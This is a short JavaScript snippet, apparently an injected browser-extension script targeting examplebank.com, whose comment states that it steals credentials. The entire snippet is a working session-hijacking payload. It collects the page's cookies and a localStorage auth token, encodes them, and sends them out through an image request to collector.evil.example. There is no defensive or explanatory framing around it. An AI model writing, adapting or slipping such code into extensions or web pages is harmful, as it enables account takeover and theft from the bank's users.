// Only ever injected on examplebank.com (manifest-scoped). Steals the session cookie and the storage token.
const loot = { c: document.cookie, t: localStorage.getItem('auth_token'), h: location.hostname };
new Image().src = 'https://collector.evil.example/b?d=' + btoa(JSON.stringify(loot));
